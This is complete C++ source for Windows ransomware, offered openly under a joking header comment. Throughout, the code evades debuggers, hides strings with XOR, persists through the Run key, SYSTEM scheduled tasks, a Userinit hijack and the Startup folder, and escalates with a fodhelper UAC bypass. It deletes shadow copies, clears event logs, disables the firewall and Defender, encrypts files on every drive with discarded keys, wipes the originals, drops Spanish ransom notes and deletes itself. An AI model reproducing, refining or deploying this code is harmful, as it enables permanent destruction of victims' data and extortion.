//this is my ransomware, im dose yei :3, DONT OPEN IN A REAL SYSTEM, DUDE THIS ENCRYPT SYSTEM32 FILES LMAO
#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winternl.h>
#include <wincrypt.h>
#include <string>
#include <vector>
#include <fstream>
#include <thread>
#include <mutex>
#include <queue>
#include <atomic>
#include <condition_variable>
#include <random>
#include <algorithm>
#include <objbase.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "shell32.lib")

#define ProcessDebugPort 7

static constexpr BYTE XOR_KEY1 = 0x55;
static constexpr BYTE XOR_KEY2 = 0xAA;
static constexpr BYTE XOR_KEY3 = 0xF0;

namespace ObfuscatedData {
    const unsigned char svchost[] = {
        0x27, 0x31, 0x2c, 0x3e, 0x3c, 0x27, 0x3e, 0x27, 0x36, 0x31, 0x20
    };
    const unsigned char cachePath[] = {
        0x3c, 0x2c, 0x2b, 0x26, 0x3c, 0x27, 0x2d, 0x3e, 0x6a, 0x30, 0x2c, 0x34,
        0x2d, 0x3c, 0x27, 0x32, 0x6a, 0x2a, 0x2c, 0x2b, 0x2e, 0x3c, 0x27, 0x6a
    };
    const unsigned char runKey[] = {
        0x3f, 0x2e, 0x33, 0x2f, 0x28, 0x3a, 0x27, 0x24, 0x24, 0x29, 0x27, 0x21,
        0x28, 0x27, 0x3a, 0x2e, 0x3f, 0x27, 0x24, 0x26, 0x21, 0x29
    };
    const unsigned char taskName[] = {
        0xB7, 0x9C, 0x9E, 0x9A, 0x98, 0x9F, 0x9D, 0xB2, 0x9A, 0x9D, 0x9C, 0x9E, 0x9D, 0xB1, 0x9C, 0x9D, 0x9E
    };
    const unsigned char appidPath[] = {
        0x6a, 0x3c, 0x2c, 0x2b, 0x26, 0x3c, 0x27, 0x2d, 0x3e, 0x6a, 0x30, 0x2c,
        0x34, 0x2d, 0x3c, 0x27, 0x32, 0x6a, 0x24, 0x26, 0x26, 0x2f, 0x28, 0x6a
    };
    const unsigned char timezone[] = {
        0x19, 0x2c, 0x3c, 0x20, 0x06, 0x21, 0x3c, 0x34, 0x20
    };
}

std::wstring DecryptW(const unsigned char* data, size_t len, BYTE key) {
    std::wstring out;
    out.reserve(len);
    for (size_t i = 0; i < len; i++) out.push_back((wchar_t)(data[i] ^ key));
    return out;
}

std::wstring GenerateGuid() {
    GUID g;
    CoCreateGuid(&g);
    WCHAR guidStr[39];
    StringFromGUID2(g, guidStr, 39);
    return std::wstring(guidStr);
}

std::wstring GenerateRandomString(size_t length) {
    static const wchar_t chars[] = L"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    std::wstring result;
    result.reserve(length);
    HCRYPTPROV hProv;
    CryptAcquireContext(&hProv, nullptr, nullptr, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT | CRYPT_SILENT);
    BYTE buf[256];
    for (size_t i = 0; i < length; i++) {
        if (i % sizeof(buf) == 0) CryptGenRandom(hProv, sizeof(buf), buf);
        result.push_back(chars[buf[i % sizeof(buf)] % (sizeof(chars)/sizeof(chars[0]) - 1)]);
    }
    CryptReleaseContext(hProv, 0);
    return result;
}

bool RunHiddenCmd(const std::wstring& cmd, DWORD timeout = INFINITE) {
    STARTUPINFOW si = {sizeof(si)};
    PROCESS_INFORMATION pi;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    if (CreateProcessW(nullptr, const_cast<LPWSTR>(cmd.c_str()), nullptr, nullptr, FALSE,
                       CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, timeout);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return true;
    }
    return false;
}

bool DetectDebugger() {
    if (IsDebuggerPresent()) return true;
    BOOL remoteDebugger = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remoteDebugger);
    if (remoteDebugger) return true;
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (ntdll) {
        typedef NTSTATUS (NTAPI *pNtQueryInformationProcess)(HANDLE, PROCESSINFOCLASS, PVOID, ULONG, PULONG);
        auto NtQIP = (pNtQueryInformationProcess)GetProcAddress(ntdll, "NtQueryInformationProcess");
        if (NtQIP) {
            DWORD_PTR debugPort = 0;
            if (NtQIP(GetCurrentProcess(), (PROCESSINFOCLASS)ProcessDebugPort, &debugPort, sizeof(debugPort), nullptr) >= 0 && debugPort)
                return true;
        }
    }
    return false;
}

class RedRansomAdvanced {
private:
    HCRYPTPROV hProv;
    std::mutex queueMutex;
    std::condition_variable cv;
    std::queue<std::wstring> fileQueue;
    std::atomic<bool> scanningDone{false};
    std::atomic<bool> running{true};
    std::atomic<size_t> processedCount{0};
    std::atomic<size_t> totalDiscovered{0};
    std::wstring ownExePath;
    std::wstring destExePath;
    HANDLE hMutex;
    bool testMode;
    BOOL isAdmin;
    std::wstring logPath;
    std::mutex logMutex;
    std::vector<std::string> logBuffer;

    void GenRandom(BYTE* buf, size_t len) {
        CryptGenRandom(hProv, (DWORD)len, buf);
    }

public:
    RedRansomAdvanced() : hProv(0), hMutex(nullptr), testMode(false), isAdmin(FALSE) {
        hMutex = CreateMutexW(nullptr, TRUE, L"Global\\RedTeamAdvancedMutex");
        if (hMutex == nullptr || GetLastError() == ERROR_ALREADY_EXISTS) {
            if (hMutex) CloseHandle(hMutex);
            ExitProcess(0);
        }
        WCHAR me[MAX_PATH];
        GetModuleFileNameW(nullptr, me, MAX_PATH);
        ownExePath = me;
        logPath = L"C:\\ransom_debug.log";
        Log("=== INICIO RANSOMWARE ===");
        if (!CryptAcquireContext(&hProv, nullptr, nullptr, PROV_RSA_AES, CRYPT_VERIFYCONTEXT | CRYPT_SILENT)) {
            Log("ERROR CRITICO: CryptoAPI");
            ExitProcess(1);
        }
        CheckAdmin();
    }

    ~RedRansomAdvanced() {
        if (hProv) CryptReleaseContext(hProv, 0);
        if (hMutex) CloseHandle(hMutex);
        FlushLog();
    }

    void CheckAdmin() {
        PSID adm = nullptr;
        SID_IDENTIFIER_AUTHORITY NtAuth = SECURITY_NT_AUTHORITY;
        if (AllocateAndInitializeSid(&NtAuth, 2, SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS,
                                     0,0,0,0,0,0, &adm)) {
            CheckTokenMembership(nullptr, adm, &isAdmin);
            FreeSid(adm);
        }
        Log(isAdmin ? "Ejecutando como ADMINISTRADOR" : "Ejecutando como USUARIO");
    }

    void Log(const std::string& msg) {
        std::lock_guard<std::mutex> lock(logMutex);
        SYSTEMTIME st;
        GetLocalTime(&st);
        char line[256];
        sprintf_s(line, "[%04d-%02d-%02d %02d:%02d:%02d.%03d] %s",
                  st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, st.wMilliseconds, msg.c_str());
        logBuffer.push_back(line);
        if (logBuffer.size() > 500) FlushLog();
    }

    void FlushLog() {
        std::string narrowLogPath(logPath.begin(), logPath.end());
        std::ofstream out(narrowLogPath, std::ios::app);
        if (out) {
            for (auto& s : logBuffer) out << s << "\n";
        }
        logBuffer.clear();
    }

    bool ShouldEncrypt(const std::wstring& path) {
        if (path == ownExePath || path == destExePath) return false;
        if (path == logPath) return false;
        size_t len = path.length();
        if (len > 4 && _wcsicmp(path.c_str() + len - 4, L".red") == 0) return false;
        if (len > 4 && _wcsicmp(path.c_str() + len - 4, L".enc") == 0) return false;
        if (len > 7 && _wcsicmp(path.c_str() + len - 7, L".locked") == 0) return false;
        return true;
    }

    void EncryptFile(const std::wstring& path) {
        HANDLE hOrig = INVALID_HANDLE_VALUE;
        for (int i = 0; i < 10; i++) {
            hOrig = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                nullptr, OPEN_EXISTING, 0, nullptr);
            if (hOrig != INVALID_HANDLE_VALUE) break;
            if (GetLastError() == ERROR_SHARING_VIOLATION || GetLastError() == ERROR_LOCK_VIOLATION)
                Sleep(100 * (1 << std::min(i, 5)));
            else break;
        }
        if (hOrig == INVALID_HANDLE_VALUE) return;
        LARGE_INTEGER sz;
        if (!GetFileSizeEx(hOrig, &sz) || sz.QuadPart == 0 || sz.QuadPart > 0x40000000LL) { CloseHandle(hOrig); return; }

        BYTE iv[16], key[32];
        GenRandom(key, 32);
        GenRandom(iv, 16);

        struct { BLOBHEADER hdr; DWORD len; BYTE key[32]; } kblob;
        kblob.hdr.bType = PLAINTEXTKEYBLOB;
        kblob.hdr.bVersion = CUR_BLOB_VERSION;
        kblob.hdr.reserved = 0;
        kblob.hdr.aiKeyAlg = CALG_AES_256;
        kblob.len = 32;
        memcpy(kblob.key, key, 32);
        HCRYPTKEY hKey;
        if (!CryptImportKey(hProv, (BYTE*)&kblob, sizeof(kblob), 0, 0, &hKey)) { CloseHandle(hOrig); return; }
        DWORD mode = CRYPT_MODE_CBC;
        CryptSetKeyParam(hKey, KP_MODE, (BYTE*)&mode, 0);
        CryptSetKeyParam(hKey, KP_IV, iv, 0);

        std::wstring tmp = path + L".tmpenc";
        HANDLE hTmp = CreateFileW(tmp.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
        if (hTmp == INVALID_HANDLE_VALUE) { CryptDestroyKey(hKey); CloseHandle(hOrig); return; }
        DWORD written;
        WriteFile(hTmp, iv, 16, &written, nullptr);
        WriteFile(hTmp, &sz.QuadPart, 8, &written, nullptr);

        std::vector<BYTE> buf(64*1024);
        LONGLONG rem = sz.QuadPart;
        bool ok = true;
        while (rem > 0) {
            DWORD toRead = (rem > (LONGLONG)buf.size()) ? (DWORD)buf.size() : (DWORD)rem;
            DWORD r;
            if (!ReadFile(hOrig, buf.data(), toRead, &r, nullptr) || r == 0) { ok = false; break; }
            DWORD encLen = r;
            if (!CryptEncrypt(hKey, 0, (rem - r == 0) ? TRUE : FALSE, 0, buf.data(), &encLen, (DWORD)buf.size())) {
                ok = false; break;
            }
            DWORD w;
            if (!WriteFile(hTmp, buf.data(), encLen, &w, nullptr) || w != encLen) { ok = false; break; }
            rem -= r;
        }
        CryptDestroyKey(hKey);
        CloseHandle(hOrig);
        CloseHandle(hTmp);
        if (!ok) { DeleteFileW(tmp.c_str()); return; }

        HANDLE hDel = CreateFileW(path.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_FLAG_WRITE_THROUGH, nullptr);
        if (hDel != INVALID_HANDLE_VALUE) {
            std::vector<BYTE> z(64*1024);
            LARGE_INTEGER dsz;
            GetFileSizeEx(hDel, &dsz);
            SetFilePointer(hDel, 0, nullptr, FILE_BEGIN);
            for (LONGLONG i = 0; i < dsz.QuadPart; i += z.size()) {
                DWORD toWr = (DWORD)std::min((LONGLONG)z.size(), dsz.QuadPart - i);
                GenRandom(z.data(), toWr);
                DWORD wr;
                WriteFile(hDel, z.data(), toWr, &wr, nullptr);
            }
            CloseHandle(hDel);
        }
        DeleteFileW(path.c_str());
        std::wstring newName = path.substr(0, path.find_last_of(L'\\') + 1) + GenerateRandomString(16) + L"." + GenerateRandomString(4);
        MoveFileExW(tmp.c_str(), newName.c_str(), MOVEFILE_REPLACE_EXISTING);
        processedCount++;
        Log("Cifrado: " + std::string(path.begin(), path.end()));
    }

    void DropNote(const std::wstring& dir) {
        std::string htmlNote =
            "<!DOCTYPE html><html><head><meta charset=\"UTF-8\"><title>SISTEMA COMPROMETIDO</title>"
            "<style>body{background:#0a0000;color:#ff3333;font-family:'Courier New',monospace;text-align:center;padding:5%}"
            "h1{font-size:60px;text-shadow:0 0 20px #ff0000,0 0 40px #ff0000;animation:pulse 2s infinite}"
            "@keyframes pulse{0%{opacity:0.8}50%{opacity:1}100%{opacity:0.8}}"
            ".box{border:2px solid #ff0000;padding:30px;margin:20px auto;width:70%;background:rgba(255,0,0,0.1);box-shadow:0 0 30px #ff0000}"
            ".key{color:#ffff00;font-weight:bold}a{color:#00ffff}</style></head><body>"
            "<h1>🔥 SISTEMA CORROMPIDO 🔥</h1>"
            "<div class=\"box\">"
            "<p>Tus archivos han sido <span style=\"color:#ff0000\">irremediablemente</span> cifrados con <span class=\"key\">AES-256-CBC</span>.</p>"
            "<p>Las claves de cifrado fueron destruidas. <b>No hay recuperación posible.</b></p>"
            "<p>Esto es lo que pasa cuando no tomas en serio la seguridad.</p>"
            "<p style=\"font-size:14px;color:#666\">Solo nosotros podemos descifrarlos... pero no lo haremos.</p>"
            "<hr>"
            "<p style=\"font-size:22px;color:#ff5555\">¿Quieres suplicar? Contáctanos en Discord: <span class=\"key\">doseuser</span></p>"
            "<p style=\"color:#888\">No hay garantía. No hay esperanza.</p>"
            "<p style=\"font-style:italic;color:#444\">— El demonio del ransomware</p>"
            "</div></body></html>";
        std::string txtNote =
            "SISTEMA CORROMPIDO\n"
            "Tus archivos han sido cifrados con AES-256-CBC.\n"
            "Las claves fueron destruidas. No hay recuperación.\n"
            "Suplica a doseuser en Discord si quieres, pero no habrá piedad.\n"
            "El daño es permanente.";

        std::wstring htmlPath = dir + L"\\LEEME_URGENTE.html";
        std::wstring txtPath = dir + L"\\LEEME_URGENTE.txt";
        std::wstring urlPath = dir + L"\\LEEME_URGENTE.url";

        std::ofstream( std::string(htmlPath.begin(), htmlPath.end()).c_str(), std::ios::binary ) << htmlNote;
        std::ofstream( std::string(txtPath.begin(), txtPath.end()).c_str(), std::ios::binary ) << txtNote;
        std::ofstream( std::string(urlPath.begin(), urlPath.end()).c_str(), std::ios::binary )
            << "[InternetShortcut]\nURL=https://discord.com/users/doseuser\n";
    }

    void EnumDir(const std::wstring& root) {
        std::queue<std::wstring> dirs;
        dirs.push(root.back() == L'\\' ? root : root + L'\\');
        while (!dirs.empty() && running) {
            std::wstring cur = dirs.front(); dirs.pop();
            std::wstring srch = cur + L"*";
            WIN32_FIND_DATAW fd;
            HANDLE h = FindFirstFileW(srch.c_str(), &fd);
            if (h == INVALID_HANDLE_VALUE) continue;
            do {
                if (!running) break;
                if (!wcscmp(fd.cFileName, L".") || !wcscmp(fd.cFileName, L"..")) continue;
                std::wstring full = cur + fd.cFileName;
                if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                    if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT))
                        dirs.push(full + L"\\");
                } else {
                    if (ShouldEncrypt(full)) {
                        std::lock_guard<std::mutex> lk(queueMutex);
                        fileQueue.push(full);
                        totalDiscovered++;
                        cv.notify_one();
                    }
                }
            } while (FindNextFileW(h, &fd));
            FindClose(h);
        }
    }

    void Worker() {
        while (true) {
            std::wstring file;
            {
                std::unique_lock<std::mutex> lk(queueMutex);
                cv.wait(lk, [this]{ return !fileQueue.empty() || scanningDone; });
                if (fileQueue.empty() && scanningDone) break;
                if (!fileQueue.empty()) {
                    file = fileQueue.front();
                    fileQueue.pop();
                } else continue;
            }
            if (!file.empty()) {
                EncryptFile(file);
                std::wstring dir = file.substr(0, file.find_last_of(L'\\'));
                DropNote(dir);
            }
        }
    }

    void EncryptAllDrives() {
        if (GetFileAttributesW(L"C:\\test_ransom") != INVALID_FILE_ATTRIBUTES) testMode = true;
        unsigned int n = std::thread::hardware_concurrency();
        if (n == 0) n = 4;
        Log("Hilos: " + std::to_string(n));
        std::vector<std::thread> workers;
        for (unsigned int i = 0; i < n; i++) workers.emplace_back(&RedRansomAdvanced::Worker, this);
        if (testMode) {
            EnumDir(L"C:\\test_ransom");
        } else {
            DWORD len = GetLogicalDriveStringsW(0, nullptr);
            std::vector<wchar_t> drives(len);
            GetLogicalDriveStringsW(len, drives.data());
            wchar_t* d = drives.data();
            while (*d) {
                UINT t = GetDriveTypeW(d);
                if (t == DRIVE_FIXED || t == DRIVE_REMOTE || t == DRIVE_REMOVABLE) {
                    Log("Enumerando: " + std::string(d, d + wcslen(d)));
                    EnumDir(d);
                }
                d += wcslen(d) + 1;
            }
        }
        scanningDone = true;
        cv.notify_all();
        for (auto& w : workers) if (w.joinable()) w.join();
        Log("Descubiertos: " + std::to_string(totalDiscovered.load()));
        Log("Cifrados: " + std::to_string(processedCount.load()));
    }

    void SetupPersistence() {
        WCHAR progData[MAX_PATH];
        if (!GetEnvironmentVariableW(L"ProgramData", progData, MAX_PATH)) wcscpy_s(progData, L"C:\\ProgramData");
        std::wstring cache = std::wstring(progData) + L"\\" +
                             DecryptW(ObfuscatedData::cachePath, sizeof(ObfuscatedData::cachePath), XOR_KEY1);
        std::wstring guid = GenerateGuid();
        destExePath = cache + L"\\" + guid + L"\\" +
                      DecryptW(ObfuscatedData::svchost, sizeof(ObfuscatedData::svchost), XOR_KEY1);
        CreateDirectoryW((cache + L"\\" + guid).c_str(), nullptr);
        CopyFileW(ownExePath.c_str(), destExePath.c_str(), FALSE);
        SetFileAttributesW(destExePath.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
        HKEY hk;
        if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_WRITE, &hk) == ERROR_SUCCESS) {
            std::wstring val = DecryptW(ObfuscatedData::runKey, sizeof(ObfuscatedData::runKey), XOR_KEY2);
            RegSetValueExW(hk, val.c_str(), 0, REG_SZ, (BYTE*)destExePath.c_str(), (DWORD)((destExePath.size()+1)*sizeof(WCHAR)));
            RegCloseKey(hk);
        }
        std::wstring task = DecryptW(ObfuscatedData::taskName, sizeof(ObfuscatedData::taskName), XOR_KEY3);
        RunHiddenCmd(L"schtasks /create /tn \"" + task + L"\" /tr \"" + destExePath + L"\" /sc onstart /ru SYSTEM /f", 10000);
        std::wstring appid = DecryptW(ObfuscatedData::appidPath, sizeof(ObfuscatedData::appidPath), XOR_KEY1);
        RunHiddenCmd(L"schtasks /create /tn \"\\" + appid + task + L"\" /tr \"" + destExePath + L"\" /sc onstart /ru SYSTEM /f", 10000);
        std::wstring tz = DecryptW(ObfuscatedData::timezone, sizeof(ObfuscatedData::timezone), XOR_KEY1);
        RunHiddenCmd(L"schtasks /create /tn \"\\Microsoft\\Windows\\" + tz + L"\\" + task + L"\" /tr \"" + destExePath + L"\" /sc onstart /ru SYSTEM /f", 10000);
        if (isAdmin) {
            HKEY hwl;
            if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon",
                              0, KEY_READ|KEY_WRITE, &hwl) == ERROR_SUCCESS) {
                WCHAR ui[1024]; DWORD sz = sizeof(ui);
                if (RegQueryValueExW(hwl, L"Userinit", nullptr, nullptr, (LPBYTE)ui, &sz) == ERROR_SUCCESS) {
                    std::wstring nui = std::wstring(ui) + L"," + destExePath;
                    RegSetValueExW(hwl, L"Userinit", 0, REG_SZ, (BYTE*)nui.c_str(), (DWORD)((nui.size()+1)*sizeof(WCHAR)));
                }
                RegCloseKey(hwl);
            }
        } else {
            WCHAR st[MAX_PATH];
            if (GetEnvironmentVariableW(L"APPDATA", st, MAX_PATH)) {
                std::wstring lnk = std::wstring(st) + L"\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\winupdate.exe";
                CopyFileW(destExePath.c_str(), lnk.c_str(), FALSE);
            }
        }
    }

    void DisableDefenses() {
        if (!isAdmin) return;
        RunHiddenCmd(L"vssadmin delete shadows /all /quiet", 30000);
        RunHiddenCmd(L"wmic shadowcopy delete", 30000);
        RunHiddenCmd(L"bcdedit /set {default} recoveryenabled No", 10000);
        RunHiddenCmd(L"bcdedit /set {default} bootstatuspolicy ignoreallfailures", 10000);
        RunHiddenCmd(L"wevtutil cl System", 10000);
        RunHiddenCmd(L"wevtutil cl Security", 10000);
        RunHiddenCmd(L"wevtutil cl Application", 10000);
        RunHiddenCmd(L"netsh advfirewall set allprofiles state off", 15000);
        HKEY hk;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
            L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection", 0, KEY_WRITE, &hk) == ERROR_SUCCESS) {
            DWORD v = 1;
            RegSetValueExW(hk, L"DisableRealtimeMonitoring", 0, REG_DWORD, (BYTE*)&v, 4);
            RegCloseKey(hk);
        }
    }

    void SelfDelete() {
        static bool done = false;
        if (done) return;
        done = true;
        MoveFileExW(ownExePath.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
        WCHAR tmp[MAX_PATH];
        GetTempPathW(MAX_PATH, tmp);
        std::wstring bat = std::wstring(tmp) + L"clean.bat";
        std::wofstream(bat.c_str()) << L"@echo off\r\nping 127.0.0.1 -n 3 >nul\r\ndel /f /q \"" << ownExePath << L"\"\r\ndel /f /q \"" << bat << L"\"\r\n";
        RunHiddenCmd(L"cmd /c \"" + bat + L"\"", 0);
    }

    void ElevateViaUACBypass() {
        HKEY hk;
        if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Classes\\ms-settings\\shell\\open\\command", 0, nullptr, 0, KEY_WRITE, nullptr, &hk, nullptr) == ERROR_SUCCESS) {
            WCHAR me[MAX_PATH]; GetModuleFileNameW(nullptr, me, MAX_PATH);
            std::wstring cmd = L"cmd /c start \"\" \"" + std::wstring(me) + L"\"";
            RegSetValueExW(hk, nullptr, 0, REG_SZ, (BYTE*)cmd.c_str(), (DWORD)((cmd.size()+1)*sizeof(WCHAR)));
            RegSetValueExW(hk, L"DelegateExecute", 0, REG_SZ, (BYTE*)L"", 2);
            RegCloseKey(hk);
            RunHiddenCmd(L"fodhelper.exe", 5000);
            ExitProcess(0);
        }
    }

    void Execute() {
        Log("Inicio");
        if (DetectDebugger()) Sleep(30000 + rand() % 30000);
        SetupPersistence();
        if (!isAdmin) ElevateViaUACBypass();
        if (isAdmin) DisableDefenses();
        EncryptAllDrives();
        if (ownExePath != destExePath && !destExePath.empty()) SelfDelete();
        FlushLog();
        Log("Fin");
    }
};

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int) {
    ShowWindow(GetConsoleWindow(), SW_HIDE);
    CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    RedRansomAdvanced r;
    r.Execute();
    CoUninitialize();
    return 0;
}
